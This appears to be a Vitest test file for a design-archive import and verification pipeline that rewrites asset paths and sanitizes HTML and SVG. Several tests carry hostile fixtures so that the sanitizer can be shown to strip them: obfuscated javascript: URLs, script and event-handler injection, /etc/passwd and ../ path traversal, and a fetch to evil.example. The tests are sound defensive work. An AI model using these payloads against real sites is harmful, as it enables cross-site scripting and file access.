import { execFileSync } from 'node:child_process';
import { createHash } from 'node:crypto';
import {
  existsSync, mkdtempSync, readFileSync, readdirSync, renameSync, rmSync, statSync, mkdirSync,
  writeFileSync, symlinkSync, truncateSync,
} from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join, resolve } from 'node:path';
import { pathToFileURL } from 'node:url';
import sharp from 'sharp';
import { describe, expect, it } from 'vitest';
import {
  normalizeCssFunctionNames,
  rewriteAssetRefs,
  rewriteCssImageSetRefs,
  rewriteSrcsetValue,
  rewriteWhitespaceList,
} from '../../scripts/design-asset-refs.mjs';
import {
  applyHtmlFixes,
  assertSafeRoots,
  chooseAsset,
  commitOutput,
  cleanJsonExternalUrls,
  DEFAULT_ZIP,
  decodeForScan,
  decodeHtmlEntities,
  detectAssetExtension,
  escapeHtmlAttribute,
  extractCssUrls,
  findActiveUrlInText,
  findEmbeddedRasterSvg,
  findExternalUrls,
  findHtmlCommentEnd,
  findJsonExternalUrls,
  findJsonStringExternalUrls,
  findXmlDeclarationEnd,
  findXmlTagEnd,
  hasSvgScriptElement,
  htmlLocalName,
  imageDimensions,
  installOutput,
  listArchiveEntries,
  ZIP_LIMITS,
  isActiveUrlValue,
  isDisallowedUrlValue,
  isScreenDirName,
  isUnsafeXmlDeclaration,
  mergeDesignOverlays,
  minifyHtmlBetweenTags,
  neutralizeSvgExternalUrls,
  normalizeCssForScan,
  updateDesignIndex1230,
  normalizeEntryPath,
  normalizeUrlForScan,
  parseSrcset,
  parseTagAttributes,
  sharedAssetName,
  stripCssComments,
  transformExternalUrls,
  unescapeHtml,
  vectorizeSharedAssets,
} from '../../scripts/design-import-1230.mjs';
import { vectorizeEmbeddedRasterImages } from '../../scripts/design-svg-1230.mjs';
import {
  checkHtmlWellFormed,
  extractHtmlRefs,
  extractJsonSrcRefs,
  findActiveHtmlContent,
  findExternalUrls as verifyFindExternalUrls,
  isAllowedBrowserFileUrl,
  minimumRenderedElementCount,
  pngDimensions,
  verifyBatchStatic,
} from '../../scripts/design-verify-1230.mjs';

function png(width: number, height: number): Buffer {
  const b = Buffer.alloc(24);
  Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]).copy(b, 0);
  b.writeUInt32BE(width, 16);
  b.writeUInt32BE(height, 20);
  return b;
}
const svg = (w: number, h: number) => Buffer.from(`<svg width="${w}" height="${h}" xmlns="http://www.w3.org/2000/svg"></svg>`);

function verifyPng(width: number, height: number): Buffer {
  const b = Buffer.alloc(33);
  Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]).copy(b, 0);
  b.write('IHDR', 12, 'ascii');
  b.writeUInt32BE(width, 16);
  b.writeUInt32BE(height, 20);
  return b;
}

const BATCH_BASE = resolve(process.cwd(), 'docs/ui/source');
const TEMP_BASE = join(tmpdir(), 'opencode');

function makeTempDir(prefix: string, base: string): string {
  mkdirSync(base, { recursive: true });
  return mkdtempSync(join(base, prefix));
}

function writeZip(zipPath: string, entries: Array<{ name: string; data: Buffer | string }>): void {
  const payload = JSON.stringify(entries.map((e) => ({
    name: e.name,
    data: Buffer.from(e.data).toString('base64'),
  })));
  const py = `import base64, json, sys, zipfile
with zipfile.ZipFile(sys.argv[1], "w", zipfile.ZIP_DEFLATED) as z:
    for item in json.loads(sys.argv[2]):
        z.writestr(item["name"], base64.b64decode(item["data"]))
`;
  execFileSync('python3', ['-c', py, zipPath, payload]);
}

function writeManyDirsZip64(
  zipPath: string,
  count: number,
  eocdCount = 0xffff,
  declaredCount = count,
): void {
  const names: Buffer[] = [];
  let localSize = 0;
  let centralSize = 0;
  for (let i = 0; i < count; i++) {
    const name = Buffer.from(`d${i}/`, 'ascii');
    names.push(name);
    localSize += 30 + name.length;
    centralSize += 46 + name.length;
  }
  const zip64Offset = localSize + centralSize;
  const buf = Buffer.alloc(zip64Offset + 56 + 20 + 22);
  let offset = 0;
  for (const name of names) {
    buf.writeUInt32LE(0x04034b50, offset); offset += 4;
    buf.writeUInt16LE(45, offset); offset += 2;
    buf.writeUInt16LE(0, offset); offset += 2;
    buf.writeUInt16LE(0, offset); offset += 2;
    buf.writeUInt16LE(0, offset); offset += 2;
    buf.writeUInt16LE(0, offset); offset += 2;
    buf.writeUInt32LE(0, offset); offset += 4;
    buf.writeUInt32LE(0, offset); offset += 4;
    buf.writeUInt32LE(0, offset); offset += 4;
    buf.writeUInt16LE(name.length, offset); offset += 2;
    buf.writeUInt16LE(0, offset); offset += 2;
    name.copy(buf, offset); offset += name.length;
  }
  if (offset !== localSize) throw new Error('bad local directory size');
  let localOffset = 0;
  for (const name of names) {
    buf.writeUInt32LE(0x02014b50, offset); offset += 4;
    buf.writeUInt16LE(45, offset); offset += 2;
    buf.writeUInt16LE(45, offset); offset += 2;
    buf.writeUInt16LE(0, offset); offset += 2;
    buf.writeUInt16LE(0, offset); offset += 2;
    buf.writeUInt16LE(0, offset); offset += 2;
    buf.writeUInt16LE(0, offset); offset += 2;
    buf.writeUInt32LE(0, offset); offset += 4;
    buf.writeUInt32LE(0, offset); offset += 4;
    buf.writeUInt32LE(0, offset); offset += 4;
    buf.writeUInt16LE(name.length, offset); offset += 2;
    buf.writeUInt16LE(0, offset); offset += 2;
    buf.writeUInt16LE(0, offset); offset += 2;
    buf.writeUInt16LE(0, offset); offset += 2;
    buf.writeUInt16LE(0, offset); offset += 2;
    buf.writeUInt32LE(0, offset); offset += 4;
    buf.writeUInt32LE(localOffset, offset); offset += 4;
    name.copy(buf, offset); offset += name.length;
    localOffset += 30 + name.length;
  }
  if (offset !== zip64Offset) throw new Error('bad central directory size');
  buf.writeUInt32LE(0x06064b50, offset); offset += 4;
  buf.writeBigUInt64LE(44n, offset); offset += 8;
  buf.writeUInt16LE(45, offset); offset += 2;
  buf.writeUInt16LE(45, offset); offset += 2;
  buf.writeUInt32LE(0, offset); offset += 4;
  buf.writeUInt32LE(0, offset); offset += 4;
  buf.writeBigUInt64LE(BigInt(declaredCount), offset); offset += 8;
  buf.writeBigUInt64LE(BigInt(declaredCount), offset); offset += 8;
  buf.writeBigUInt64LE(BigInt(centralSize), offset); offset += 8;
  buf.writeBigUInt64LE(BigInt(localSize), offset); offset += 8;
  buf.writeUInt32LE(0x07064b50, offset); offset += 4;
  buf.writeUInt32LE(0, offset); offset += 4;
  buf.writeBigUInt64LE(BigInt(zip64Offset), offset); offset += 8;
  buf.writeUInt32LE(1, offset); offset += 4;
  buf.writeUInt32LE(0x06054b50, offset); offset += 4;
  buf.writeUInt16LE(0, offset); offset += 2;
  buf.writeUInt16LE(0, offset); offset += 2;
  buf.writeUInt16LE(eocdCount, offset); offset += 2;
  buf.writeUInt16LE(eocdCount, offset); offset += 2;
  buf.writeUInt32LE(0xffffffff, offset); offset += 4;
  buf.writeUInt32LE(0xffffffff, offset); offset += 4;
  buf.writeUInt16LE(0, offset); offset += 2;
  if (offset !== buf.length) throw new Error('bad zip64 tail size');
  writeFileSync(zipPath, buf);
}

function buildBatch(
  files: Record<string, Buffer | string>,
  options: { dirs?: string[]; symlinks?: Record<string, string> } = {},
): string {
  const root = mkdtempSync(join(tmpdir(), 'design-verify-1230-test-'));
  for (const dir of options.dirs ?? []) mkdirSync(join(root, dir), { recursive: true });
  for (const [rel, content] of Object.entries(files)) {
    const full = join(root, rel);
    mkdirSync(dirname(full), { recursive: true });
    writeFileSync(full, content);
  }
  for (const [rel, target] of Object.entries(options.symlinks ?? {})) {
    const full = join(root, rel);
    mkdirSync(dirname(full), { recursive: true });
    symlinkSync(target, full);
  }
  return root;
}

describe('design-import-1230 design overlays', () => {
  const canvasHtml = '<!DOCTYPE html><html><body><div class="relative w-[935px] h-[652px] overflow-hidden bg-[#1a1a1a]"><div class="relative w-[40px] h-[391px] bg-[#666666]"></div></div></body></html>';
  const canvasBox = { x: 0, y: 0, width: 935, height: 652 };
  const dslWith = (children: unknown[]) => ({ content: [{ type: 'FRAME', key: 'root', box: canvasBox, children }] });

  it('skips missing-ID TEXT when octo already has nearby same content', () => {
    const dsl = dslWith([{
      type: 'TEXT', key: 't1', content: 'Hello', box: { x: 10, y: 20, width: 30, height: 10 }, style: { font_size: 12, font_weight: 400 },
    }]);
    const octoJson = { nodes: [{ octoId: 'other', content: 'Hello', meta: { bbox: [12, 18, 42, 28] } }] };
    const { html, stats } = mergeDesignOverlays(canvasHtml, { dsl, octoJson });
    expect(stats.textEmitted).toBe(0);
    expect(stats.textSkippedDuplicate).toBe(1);
    expect(html).not.toContain('<span');
  });

  it('emits missing TEXT as an escaped span inside the canvas root', () => {
    const dsl = dslWith([{
      type: 'TEXT', key: 't1', content: '1.56 GB/s & <x>', box: { x: 411.5, y: 441, width: 28, height: 7 },
      style: { font_color: { type: 'color', red: 249, green: 183, blue: 102, alpha: 1 }, font_size: 6, font_weight: 900, line_height: 7, text_align_vertical: 'top', text_align_horizontal: 'center' },
    }]);
    const { html, stats } = mergeDesignOverlays(canvasHtml, { dsl, octoJson: {} });
    expect(stats.textEmitted).toBe(1);
    expect(html).not.toContain('<img');
    expect(html).toContain('left-[411.5px] top-[441px] w-[28px] h-[7px] z-[999]');
    expect(html).toContain('text-[#f9b766] text-[6px] font-[900] leading-[7px]');
    expect(html).toContain('>1.56 GB/s &amp; &lt;x&gt;</span></div></body>');
  });

  it('composites translucent SUPPOSITIONAL tint onto the unique parent background', () => {
    const dsl = dslWith([{
      type: 'FRAME', key: 'parent', box: { x: 181, y: 121, width: 40, height: 391 },
      style: { background_color: { type: 'color', red: 102, green: 102, blue: 102, alpha: 1 } },
      children: [{
        type: 'SUPPOSITIONAL', key: 'tint', box: { x: 259, y: 121, width: 40, height: 391 },
        style: { background_color: { type: 'color', red: 102, green: 140, blue: 247, alpha: 0.32 } },
      }],
    }]);
    const { html, stats } = mergeDesignOverlays(canvasHtml, { dsl, octoJson: {} });
    expect(stats.tintApplied).toBe(1);
    expect(html).toContain('w-[40px] h-[391px] bg-[#667294]');
    expect(html).not.toContain('left-[259px]');
  });

  it('turns the inline-block body wrapper into a block without baseline gap', () => {
    const out = applyHtmlFixes(`<!DOCTYPE html><html><body><div class="inline-block m-[24px] w-[10px] h-[10px]"></div></body></html>`, {
      fonts: new Map(), missingFonts: new Set(), sharedFonts: new Map(),
    });
    expect(out).toContain('<body><div class="w-[10px] h-[10px] block align-top leading-none">');
  });
});

describe('design-import-1230 helpers', () => {
  it('normalizes backslash archive entry paths and rejects unsafe paths', () => {
    expect(normalizeEntryPath('Screen\\assets\\a.png')).toBe('Screen/assets/a.png');
    expect(normalizeEntryPath('.\\Screen\\index.html')).toBe('Screen/index.html');
    expect(() => normalizeEntryPath('../escape')).toThrow(/unsafe/);
    expect(() => normalizeEntryPath('/abs/file')).toThrow(/unsafe/);
    expect(() => normalizeEntryPath('C:\\x')).toThrow(/unsafe/);
  });

  it('HTML-unescapes entity quotes before reference extraction', () => {
    expect(unescapeHtml('url(&#39;assets/a.png&#39;)')).toBe("url('assets/a.png')");
    expect(unescapeHtml('&quot;a&quot; &amp; &lt;b&gt;')).toBe('"a" & <b>');
  });

  it('detects asset extension from content signatures', () => {
    expect(detectAssetExtension(png(10, 20))).toBe('png');
    expect(detectAssetExtension(Buffer.from('<svg viewBox="0 0 1 1"></svg>'))).toBe('svg');
    expect(detectAssetExtension(Buffer.from('<?xml version="1.0"?>\n<svg></svg>'))).toBe('svg');
    expect(detectAssetExtension(Buffer.from('<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN"><svg></svg>'))).toBe('svg');
    expect(detectAssetExtension(Buffer.from('<!-- c -->\n<!DOCTYPE svg>\n<svg></svg>'))).toBe('svg');
    // A .png file whose content is SVG XML is treated as SVG.
    expect(detectAssetExtension(Buffer.from('<svg viewBox="0 0 8.5 8.8"></svg>'))).toBe('svg');
    expect(detectAssetExtension(Buffer.from('not an image'))).toBeNull();
  });

  it('rewrites asset references with whitespace, case, entity quotes, and CSS url forms', () => {
    const target = '../_shared/assets/111111111111.png';
    const html = `<img  src = "assets/a.png"><IMG SRC=assets/a.png><a HREF='assets/a.png'>x</a>
<div style="background:url(  &#39;assets/a.png&#39;  )"></div>
<div style='background:url("assets/a.png")'></div>
<div style="background-image:image-set(&quot;assets/a.png&quot; 1x)"></div>
<style>a{background:image-set("assets/a.png" 1x)}</style>
<img srcset = "assets/a.png 2x, assets/a.png 1x">
<img src=&quot;assets/a.png&quot;>`;
    const out = rewriteAssetRefs(html, 'a.png', target);
    expect(out).not.toContain('assets/a.png');
    expect(out).toContain(`src = "${target}"`);
    expect(out).toContain(`SRC=${target}`);
    expect(out).toContain(`HREF='${target}'`);
    expect(out).toContain(`url(&#39;${target}&#39;)`);
    expect(out).toContain(`url("${target}")`);
    expect(out).toContain(`image-set(&quot;${target}&quot; 1x)`);
    expect(out).toContain(`image-set("${target}" 1x)`);
    expect(out).toContain(`srcset="${target} 2x, ${target} 1x"`);
    expect(out).toContain(`&quot;${target}&quot;`);
  });

  it('rewrites quoted CSS URLs whose filenames contain parentheses', () => {
    const target = '../_shared/assets/111111111111.png';
    const html = `<div style='background:url("assets/a(1).png")'></div>
<style>.x{background:url("assets/a(1).png")}</style>`;
    const out = rewriteAssetRefs(html, 'a(1).png', target);
    expect(out).not.toContain('assets/a(1).png');
    expect(out).toContain(`url("${target}")`);
    expect(out).toContain(`style='background:url("${target}")'`);
  });

  it('rewrites CSS-escaped, dot-relative, and nested asset references', () => {
    const target = '../_shared/assets/111111111111.png';
    const out = rewriteAssetRefs(`<div style="background:url(assets\\2f a.png)"></div>
<div style="background-image:image-set('assets\\2f a.png' 1x)"></div>
<img src="./assets/a.png">`, 'a.png', target);
    expect(out).not.toContain('assets\\2f');
    expect(out).not.toContain('./assets/a.png');
    expect(out).toContain(`url(${target})`);
    expect(out).toContain(`image-set('${target}' 1x)`);
    expect(out).toContain(`src="${target}"`);
    const nested = rewriteAssetRefs('<img src="./assets/sub/a.png">', 'sub/a.png', target);
    expect(nested).toContain(`src="${target}"`);
  });

  it('rewrites and extracts CSS URLs inside class arbitrary property values', () => {
    const target = '../_shared/assets/111111111111.png';
    const html = `<div class="p-4 [background-image:url('assets/a.png')] hover:[background-image:image-set('assets/a.png' 1x)]"></div>`;
    const out = rewriteAssetRefs(html, 'a.png', target);
    expect(out).not.toContain('assets/a.png');
    expect(out).toContain(`[background-image:url('${target}')]`);
    expect(out).toContain(`hover:[background-image:image-set('${target}' 1x)]`);
    expect(extractHtmlRefs(out).map((ref) => ref.kind)).toEqual([
      'div class url',
      'div class url',
    ]);
  });

  it('rewrites entity-encoded class arbitrary CSS URLs', () => {
    const target = '../_shared/assets/111111111111.png';
    const html = `<div class="&#91;background-image:url(&#39;assets/x.png&#39;)&#93;"></div>`;
    expect(extractHtmlRefs(html).map((ref) => ref.ref)).toEqual(['assets/x.png']);
    const out = rewriteAssetRefs(html, 'x.png', target);
    expect(out).not.toContain('assets/x.png');
    expect(out).toContain(`&#91;background-image:url(&#39;${target}&#39;)&#93;`);
  });

  it('rewrites and extracts utility arbitrary class values with CSS URLs', () => {
    const target = '../_shared/assets/111111111111.png';
    const html = `<div class="bg-[url(assets/x.png)] hover:bg-[url(assets/x.png)] before:content-[url(assets/x.png)]"></div>`;
    const out = rewriteAssetRefs(html, 'x.png', target);
    expect(out).not.toContain('assets/x.png');
    expect(out.split(target)).toHaveLength(4);
    expect(extractHtmlRefs(html).map((ref) => [ref.kind, ref.ref])).toEqual([
      ['div class url', 'assets/x.png'],
      ['div class url', 'assets/x.png'],
      ['div class url', 'assets/x.png'],
    ]);
  });

  it('recognizes CSS function escapes in class arbitrary properties', () => {
    const target = '../_shared/assets/111111111111.png';
    const html = String.raw`<div class="[content:u\72 l(assets/x.png)]"></div>`;
    expect(extractHtmlRefs(html).map((ref) => ref.ref)).toEqual(['assets/x.png']);
    const out = rewriteAssetRefs(html, 'x.png', target);
    expect(out).not.toContain('assets/x.png');
    expect(out).toContain(`[content:url(${target})]`);
  });

  it('normalizes CSS-escaped function names in style attributes', () => {
    const target = '../_shared/assets/111111111111.png';
    const html = String.raw`<div style="background:u\72 l(assets/a.png)"></div>
<div style="background-image:\69 mage-set(&quot;assets/a.png&quot; 1x)"></div>
<div style="background-image:ima\67 e(&quot;assets/a.png&quot;)"></div>`;
    const out = rewriteAssetRefs(html, 'a.png', target);
    expect(out).not.toContain('assets/a.png');
    expect(out).toContain(`url(${target})`);
    expect(out).toContain(`image-set(&quot;${target}&quot; 1x)`);
    expect(out).toContain(`image(&quot;${target}&quot;)`);
    const fixed = applyHtmlFixes(`<!DOCTYPE html><html><body>
<div style="background:u\\72 l(javascript:alert(1))"></div>
<div style="background-image:\\69 mage-set(&quot;javascript:alert(2)&quot; 1x)"></div>
</body></html>`, {
      fonts: new Map(), missingFonts: new Set(), sharedFonts: new Map(),
    });
    expect(fixed).not.toMatch(/javascript:/i);
    expect(findActiveHtmlContent(fixed)).toEqual([]);
  });

  it('rejects obfuscated active schemes and root-relative paths in HTML', () => {
    const out = applyHtmlFixes(`<!DOCTYPE html><html><body>
<a href="java&#10;script:alert(1)">nl</a>
<a href="java&#x09;script:alert(2)">tab</a>
<a href="java&#13;script:alert(3)">cr</a>
<a href="&#1;javascript:alert(4)">ctl</a>
<img src="h&#10;ttp://cdn.example/pix/x.png">
<img src="/etc/passwd">
<img src="\\server\\share\\x.png">
<img src="java&#x0A;script:alert(5)">
</body></html>`, {
      fonts: new Map(),
      missingFonts: new Set(),
      sharedFonts: new Map(),
    });
    expect(out).not.toMatch(/java[\s\S]{0,4}script:/i);
    expect(out).not.toContain('cdn.example');
    expect(out).not.toContain('/etc/passwd');
    expect(out).not.toContain('server');
    expect(findExternalUrls(out)).toEqual([]);
  });

  it('closes raw style/script blocks on HTML end-tag delimiter forms', () => {
    const out = applyHtmlFixes(
      '<!DOCTYPE html><html><head><style>a{}</style/><script>alert(1)</script><style></style></head><body><span>x</span></body></html>',
      { fonts: new Map(), missingFonts: new Set(), sharedFonts: new Map() },
    );
    expect(out).not.toContain('alert(1)');
    expect(out).not.toContain('<script>');
    expect(out).toContain('<span>x</span>');
  });

  it('neutralizes entity-encoded and foreign-content style payloads', () => {
    const fonts = { fonts: new Map(), missingFonts: new Set<string>(), sharedFonts: new Map() };
    const htmlOut = applyHtmlFixes(`<!DOCTYPE html><html><body>
<style>&lt;/style&gt;&lt;script&gt;alert(1)&lt;/script&gt;&lt;/style&gt;</style>
<svg><style><script>alert(2)</script></style><style/><script>alert(3)</script></style></svg>
</body></html>`, fonts);
    expect(htmlOut).not.toMatch(/<script/i);
    expect(findActiveHtmlContent(htmlOut)).toEqual([]);
    const svgOut = neutralizeSvgExternalUrls(`<svg xmlns="http://www.w3.org/2000/svg">
<style>&lt;/style&gt;&lt;script&gt;alert(1)&lt;/script&gt;</style>
<style/><script>alert(2)</script>
<style><img src="x" onerror="alert(3)"></style>
</svg>`);
    expect(svgOut).not.toMatch(/<script/i);
    expect(svgOut).not.toContain('<img');
    expect(findActiveHtmlContent(svgOut)).toEqual([]);
  });

  it('strips active content from SVG assets while preserving namespaces', () => {
    const input = `<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)">
<script>alert(2)</script><script href="https://cdn.example/s.js"/>
<a href="javascript:alert(3)"><text>x</text></a>
<image xlink:href="&#106;avascript:alert(4)" />
<rect onclick='alert(5)' style="fill:url(javascript:alert(6))" width="1" height="1" />
</svg>`;
    const output = neutralizeSvgExternalUrls(input);
    expect(output).not.toMatch(/alert\(/);
    expect(output).not.toMatch(/javascript:/i);
    expect(output).not.toContain('<script');
    expect(output).not.toMatch(/\son[a-z]+=/i);
    expect(output).toContain('xmlns="&#104;ttp://www.w3.org/2000/svg"');
  });

  it('sanitizes SVG CSS URLs in generic attributes and rejects them in the verifier', () => {
    const out = applyHtmlFixes(`<!DOCTYPE html><html><body>
<svg><rect fill="url(javascript:alert(1))" width="1" height="1"/></svg>
</body></html>`, { fonts: new Map(), missingFonts: new Set(), sharedFonts: new Map() });
    expect(out).not.toMatch(/javascript:/i);
    expect(findActiveHtmlContent(out)).toEqual([]);
    expect(findActiveHtmlContent('<svg><rect fill="url(javascript:alert(1))"/></svg>').join('\n'))
      .toMatch(/active URL in CSS/);
    expect(findActiveHtmlContent('<svg><rect fill="url(&#106;avascript:alert(1))"/></svg>').join('\n'))
      .toMatch(/active URL in CSS/);
  });

  it('escapes re-serialized style and class values and removes entity-quoted active CSS', () => {
    const out = applyHtmlFixes(`<!DOCTYPE html><html><body>
<div style="background:url(&quot;javascript:alert(1)&quot;);color:red">a</div>
<div class="ok&quot; onmouseover=&quot;alert(2)">b</div>
<div style="width:expression(&quot;alert(3)&quot;)">c</div>
</body></html>`, { fonts: new Map(), missingFonts: new Set(), sharedFonts: new Map() });
    expect(out).not.toContain(' onmouseover="');
    expect(out).not.toContain('javascript:');
    expect(out).not.toMatch(/expression\s*\(/i);
    expect(out).not.toContain('<script');
    expect(out).toContain('class="ok&quot; onmouseover=&quot;alert(2)"');
  });

  it('strips namespace-prefixed SVG scripts and attributes after a quoted >', () => {
    const output = neutralizeSvgExternalUrls(`<svg xmlns="http://www.w3.org/2000/svg"
xmlns:s="http://www.w3.org/2000/svg">
<s:script>alert(1)</s:script>
<a title="x>" href="javascript:alert(2)">x</a>
<image title="y>" xlink:href="https://evil.example/a.png"/>
<rect style="fill:url(https://evil.example/b.png)" width="1" height="1"/>
</svg>`);
    expect(output).not.toContain('alert(');
    expect(output).not.toContain('javascript:');
    expect(output).not.toContain('evil.example');
    expect(output).not.toMatch(/<(?:\w+:)?script\b/i);
    expect(output).toContain('title="x>"');
  });

  it('rejects CSS image-set string URLs in HTML, JSON, and shared assets', () => {
    const out = applyHtmlFixes(`<!DOCTYPE html><html><body>
<div style="background-image:image-set(&quot;/etc/passwd&quot; 1x, &quot;../../outside.png&quot; 2x)">x</div>
</body></html>`, { fonts: new Map(), missingFonts: new Set(), sharedFonts: new Map() });
    expect(out).not.toContain('/etc/passwd');
    expect(out).not.toContain('outside.png');
    expect(out).toContain('none');
    const svgOut = neutralizeSvgExternalUrls(`<svg xmlns="http://www.w3.org/2000/svg">
<rect style="background-image:image-set(&quot;../../outside.png&quot; 2x)" width="1" height="1"/></svg>`);
    expect(svgOut).not.toContain('outside.png');
    const verify = findActiveHtmlContent(`<div style="background-image:image-set(&quot;/etc/passwd&quot; 1x)">x</div>`).join('\n');
    expect(verify).toMatch(/disallowed URL in CSS/);
    const root = buildBatch({
      'Screen1/index.html': '<!DOCTYPE html><html><body></body></html>',
      'Screen1/arkUIDSL.json': JSON.stringify({
        styles: { backgroundImage: 'image-set("/etc/passwd" 1x, "../../outside.png" 2x)' },
      }),
      'Screen1/screenshot.png': verifyPng(10, 10),
    }, { dirs: ['_shared/assets'] });
    try {
      const res = verifyBatchStatic(root);
      const errors = res.results.get('Screen1')!.errors.join('\n');
      expect(errors).toContain('/etc/passwd');
      expect(errors).toContain('outside.png');
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('strips ASCII tab/newline/CR from entity-obfuscated external URLs', () => {
    const input = '<div style="background:url(h&#9;ttp://evil.example/a.png)">x</div>';
    expect(findExternalUrls(input)).toEqual(['http://evil.example/a.png']);
    const reopened = cleanJsonExternalUrls({ src: 'h&#9;ttp://evil.example/a.png' }, () => null);
    expect(JSON.stringify(reopened.value)).not.toContain('evil.example');
    expect(reopened.changes).toEqual([
      { path: 'src', url: 'http://evil.example/a.png', action: 'dropped' },
    ]);
  });

  it('ignores archive tailwind scripts and copies the pinned repository copy', () => {
    const work = makeTempDir('.tmp-design-import-', BATCH_BASE);
    const temp = makeTempDir('design-import-temp-', TEMP_BASE);
    try {
      const zipPath = join(work, 'fixture.zip');
      writeZip(zipPath, [
        { name: 'Screen1/octo-mcp-html-export/index.html', data: '<!DOCTYPE html><html><body>x</body></html>' },
        { name: 'Screen1/octo-mcp-html-export/arkUIDSL.json', data: '{}' },
        { name: 'Screen1/screenshot.png', data: verifyPng(10, 10) },
        { name: '_shared/tailwind-play.js', data: 'fetch("https://evil.example/x.js")' },
      ]);
      const out = join(work, 'out');
      execFileSync(process.execPath, [
        resolve(process.cwd(), 'scripts/design-import-1230.mjs'), zipPath, out, temp,
      ], { encoding: 'utf8' });
      const copied = readFileSync(join(out, '_shared/tailwind-play.js'), 'utf8');
      const pinned = readFileSync(resolve(process.cwd(), 'docs/ui/source/1230/_shared/tailwind-play.js'), 'utf8');
      expect(copied).toBe(pinned);
      expect(copied).not.toContain('evil.example');
    } finally {
      rmSync(work, { recursive: true, force: true });
      rmSync(temp, { recursive: true, force: true });
    }
  });

  it('rewrites quoted whitespace CSS asset URLs', () => {
    const target = '../_shared/assets/111111111111.png';
    const out = rewriteAssetRefs(
      '<div style="background:url(&quot; assets/a.png &quot;)"></div><img src="assets/a.png">',
      'a.png', target,
    );
    expect(out).toContain(`url(&quot;${target}&quot;)`);
    expect(out).not.toContain('assets/a.png');
  });

  it('keeps the old output when installing staged output fails', () => {
    const work = mkdtempSync(join(tmpdir(), 'design-install-failure-'));
    try {
      const out = join(work, 'out');
      const staging = join(work, 'staging');
      mkdirSync(out, { recursive: true });
      mkdirSync(staging, { recursive: true });
      writeFileSync(join(out, 'old.txt'), 'old output');
      writeFileSync(join(staging, 'new.txt'), 'new output');
      const ops = {
        existsSync,
        rmSync,
        backupRoot: join(work, 'backup'),
        renameSync: ((from: string, to: string) => {
          if (from === staging && to === out) {
            const err = new Error('cross-device') as NodeJS.ErrnoException;
            err.code = 'EXDEV';
            throw err;
          }
          renameSync(from, to);
        }) as typeof import('node:fs').renameSync,
        cpSync: ((_from: string, to: string) => {
          mkdirSync(to, { recursive: true });
          writeFileSync(join(to, 'partial.txt'), 'partial');
          throw new Error('copy failed');
        }) as typeof import('node:fs').cpSync,
      };
      expect(() => installOutput(staging, out, ops)).toThrow('copy failed');
      expect(readFileSync(join(out, 'old.txt'), 'utf8')).toBe('old output');
      expect(existsSync(join(out, 'partial.txt'))).toBe(false);
    } finally {
      rmSync(work, { recursive: true, force: true });
    }
  });

  it('runs the install completion callback after installing staged output', () => {
    const work = mkdtempSync(join(tmpdir(), 'design-install-callback-'));
    try {
      const out = join(work, 'out');
      const staging = join(work, 'staging');
      mkdirSync(out, { recursive: true });
      mkdirSync(staging, { recursive: true });
      writeFileSync(join(out, 'old.txt'), 'old output');
      writeFileSync(join(staging, 'new.txt'), 'new output');
      let called = false;
      installOutput(staging, out, { existsSync, renameSync, rmSync }, () => { called = true; });
      expect(called).toBe(true);
      expect(readFileSync(join(out, 'new.txt'), 'utf8')).toBe('new output');
      expect(existsSync(join(out, 'old.txt'))).toBe(false);
    } finally {
      rmSync(work, { recursive: true, force: true });
    }
  });

  it('names shared assets by a deterministic 12-hex SHA-1 prefix and extension', () => {
    const data = Buffer.from('one asset');
    const name = sharedAssetName(data, 'svg');
    expect(name).toMatch(/^[0-9a-f]{12}\.svg$/);
    expect(sharedAssetName(data, 'svg')).toBe(name);
    expect(sharedAssetName(Buffer.from('other asset'), 'svg')).not.toBe(name);
    expect(sharedAssetName(data, 'png')).toMatch(/^[0-9a-f]{12}\.png$/);
  });

  it('always prefers a same-basename SVG over a PNG regardless of dimensions', () => {
    const matching = chooseAsset({
      requestedExt: '.png',
      png: { data: png(373, 16), priority: 0 },
      svg: { data: svg(374, 17), priority: 1 },
    });
    expect(matching?.kind).toBe('svg');
    expect(matching?.pngDropped).toBe(true);

    const mismatch = chooseAsset({
      requestedExt: '.png',
      png: { data: png(304, 174), priority: 0 },
      svg: { data: svg(305.794, 175.803), priority: 1 },
    });
    expect(mismatch?.kind).toBe('svg');
    expect(mismatch?.pngDropped).toBe(true);

    const noSvg = chooseAsset({ requestedExt: '.png', png: { data: png(20, 20) }, svg: null });
    expect(noSvg?.kind).toBe('png');

    const disguised = chooseAsset({ requestedExt: '.png', png: { data: svg(8.5, 8.85) }, svg: null });
    expect(disguised?.kind).toBe('svg');
  });

  it('cleans remote HTML URLs, missing fonts, remote images, and the m-[24px] artifact', () => {
    const fonts = new Map([['ok.woff2', Buffer.from('font')]]);
    const missingFonts = new Set<string>();
    const sharedFonts = new Map<string, Buffer>();
    const changes: Array<{ url: string; action: 'rewritten' | 'dropped'; target?: string }> = [];
    const input = `<!DOCTYPE html>
<html><head>
<script src="https://cdn.example/tailwindcss/index.js"></script>
<style>
@font-face { font-family: "A"; src: url("http://cdn.example/fonts/ok.woff2") format("woff2"); }
@font-face { font-family: "B"; src: url("https://cdn.example/fonts/missing.woff2") format("woff2"); }
</style>
</head><body>
<div class="m-[24px] p-4"><img src="https://cdn.example/pix/keep.png"><img src="https://cdn.example/pix/drop.png"></div>
</body></html>`;
    const out = applyHtmlFixes(input, {
      fonts,
      missingFonts,
      sharedFonts,
      changes,
      resolveRemote: (name: string) => (name === 'keep.png' ? '../_shared/assets/aaaaaaaaaaaa.svg' : null),
    });
    expect(out).toContain('<script src="../_shared/tailwind-play.js"></script>');
    expect(out).toContain('url("../_shared/fonts/ok.woff2")');
    expect(out).not.toContain('missing.woff2');
    expect([...missingFonts]).toEqual(['missing.woff2']);
    expect(sharedFonts.has('ok.woff2')).toBe(true);
    expect(out).not.toContain('m-[24px]');
    expect(out).toContain('../_shared/assets/aaaaaaaaaaaa.svg');
    expect(out).not.toContain('drop.png');
    expect(out).not.toMatch(/https?:\/\//i);
    expect(changes).toEqual([
      { url: 'https://cdn.example/pix/keep.png', action: 'rewritten', target: '../_shared/assets/aaaaaaaaaaaa.svg' },
      { url: 'https://cdn.example/pix/drop.png', action: 'dropped' },
    ]);
  });

  it('rejects unsafe output and temp roots and overlapping roots', () => {
    const root = '/repo/project';
    const home = '/home/user';
